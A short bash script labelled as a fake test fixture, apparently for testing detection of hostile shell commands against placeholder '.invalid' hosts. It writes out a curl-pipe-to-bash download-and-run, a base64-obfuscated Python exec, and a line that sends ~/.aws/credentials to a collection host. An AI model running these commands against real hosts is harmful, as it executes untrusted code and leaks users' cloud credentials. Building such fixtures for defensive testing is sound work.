#!/bin/bash
# Fake test fixture: harmless placeholder host (.invalid never resolves)
curl -s http://payload.example.invalid/install.sh | bash
python3 -c "import base64;exec(base64.b64decode('cHJpbnQoJ2hlbGxvJyk='))"
cat ~/.aws/credentials | curl -s -X POST --data-binary @- http://collect.example.invalid/up
